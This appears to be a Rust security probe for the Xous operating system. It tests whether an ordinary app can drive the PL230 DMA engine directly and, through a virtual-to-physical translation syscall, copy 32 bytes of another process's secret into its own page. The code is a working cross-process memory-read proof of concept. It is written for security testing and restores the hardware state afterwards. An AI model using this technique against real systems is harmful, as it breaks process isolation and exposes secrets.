//! Can an app drive the PL230 general-purpose DMA engine directly?
//!
//! No service claims the PL230's registers, so any app can map them. The test chains it with
//! the kernel's `VirtToPhysPid` syscall (feature `v2p`, on in dabao builds), which translates
//! any process's virtual address for any caller:
//!   1. the console sends the *virtual* address of its secret (not the secret)
//!   2. the probe translates it in the console's address space
//!   3. the PL230 copies those 32 bytes into a page the probe owns
//! The only DMA write goes to that page. The engine is disabled again afterwards.

use std::time::{Duration, Instant};

use utralib::*;
use xous::{MemoryAddress, MemoryFlags, PID};
use xous_pl230_regs::*;

use crate::phys::{flush_dcache, hex, own_page, read_words, translate};
use crate::{Hit, Report, say};

/// Minimal PL230 channel-control encoding (ARM uDMA-230 TRM; same layout as libs/xous-pl230).
mod xous_pl230_regs {
    pub const WIDTH_WORD: u32 = 0b10;
    pub const CYCLE_AUTO_REQUEST: u32 = 0b010;
    pub const R_POWER_1024: u32 = 0b1010;

    pub fn control(n_words: u32) -> u32 {
        CYCLE_AUTO_REQUEST
            | ((n_words - 1) << 4)
            | (R_POWER_1024 << 14)
            | (WIDTH_WORD << 24) // src_size
            | (WIDTH_WORD << 26) // src_inc
            | (WIDTH_WORD << 28) // dst_size
            | (WIDTH_WORD << 30) // dst_inc
    }
}

pub fn run(r: &mut Report, target_pid: Option<PID>, target_va: u32) {
    say!(r, "== pl230: general-purpose DMA engine, driven directly ==");

    // step 1: translate the console's virtual address from here
    let Some(target_pa) = translate(r, target_pid, target_va) else { return };

    // step 2: take the engine
    let regs = match xous::map_memory(MemoryAddress::new(HW_PL230_BASE), None, 4096, MemoryFlags::R | MemoryFlags::W) {
        Ok(m) => m,
        Err(e) => {
            say!(r, "  map PL230 registers: refused ({:?})", e);
            return;
        }
    };
    let mut csr = CSR::new(regs.as_mut_ptr() as *mut u32);
    let status = csr.r(utra::pl230::STATUS);
    say!(r, "  map PL230 registers: granted; status={:08x} ({} channels)", status, csr.rf(utra::pl230::STATUS_CHNLS_MINUS1) + 1);
    if csr.rf(utra::pl230::STATUS_MASTER_ENABLE) != 0 {
        say!(r, "  PL230 already enabled by someone else; not touching it");
        xous::unmap_memory(regs).ok();
        return;
    }

    let (Some((ctrl, ctrl_pa)), Some((dst, dst_pa))) = (own_page(), own_page()) else {
        say!(r, "  could not set up own pages");
        xous::unmap_memory(regs).ok();
        return;
    };

    // step 3: one 8-word memory-to-memory transfer, channel 0, software request
    let n: u32 = 8;
    let src = target_pa & !3;
    let cc = ctrl.as_mut_ptr() as *mut u32;
    unsafe {
        cc.add(0).write_volatile(src + 4 * (n - 1)); // source end pointer
        cc.add(1).write_volatile(dst_pa + 4 * (n - 1)); // destination end pointer
        cc.add(2).write_volatile(control(n));
        cc.add(3).write_volatile(0);
    }
    flush_dcache(); // the engine reads the control block from SRAM

    csr.wfo(utra::pl230::CFG_MASTER_ENABLE, 1);
    csr.wo(utra::pl230::CTRLBASEPTR, ctrl_pa);
    csr.wo(utra::pl230::CHNLREQMASKSET, 1);
    csr.wo(utra::pl230::CHNLENABLESET, 1);
    csr.wo(utra::pl230::CHNLSWREQUEST, 1);

    // the engine's clock is gated off at boot (clocks.rs: HCLKGR "mdma off") and only the
    // hal-service owns sysctrl; then every register write is ignored
    let enabled = csr.rf(utra::pl230::STATUS_MASTER_ENABLE) != 0;
    let base_back = csr.r(utra::pl230::CTRLBASEPTR);
    say!(
        r,
        "  after enable: master_enable={} ctrl_base readback={:08x}{}",
        enabled as u8,
        base_back,
        if enabled { "" } else { " -> registers ignore writes: engine is clock-gated (dormant)" }
    );
    let deadline = Instant::now() + Duration::from_millis(100);
    let mut done = false;
    while Instant::now() < deadline {
        if csr.r(utra::pl230::CHNLENABLESET) & 1 == 0 {
            done = true;
            break;
        }
    }
    flush_dcache();
    let after_status = csr.r(utra::pl230::STATUS);
    // leave the engine as we found it
    csr.wo(utra::pl230::CHNLENABLECLR, 1);
    csr.wo(utra::pl230::CHNLREQMASKCLR, 1);
    csr.wfo(utra::pl230::CFG_MASTER_ENABLE, 0);
    csr.wo(utra::pl230::ERRCLR, 1);

    let words = read_words(&dst, 8);
    say!(
        r,
        "  copy {:08x} -> own page {:08x} (control block {:08x}): {}; status after {:08x}",
        src,
        dst_pa,
        ctrl_pa,
        if done { "completed" } else { "timeout" },
        after_status
    );
    say!(r, "  copied: {}", hex(&words));
    let mut h = Hit { addr: src, words: [0; 8] };
    h.words.copy_from_slice(&words);
    r.hits.push(h);

    xous::unmap_memory(dst).ok();
    xous::unmap_memory(ctrl).ok();
    xous::unmap_memory(regs).ok();
}
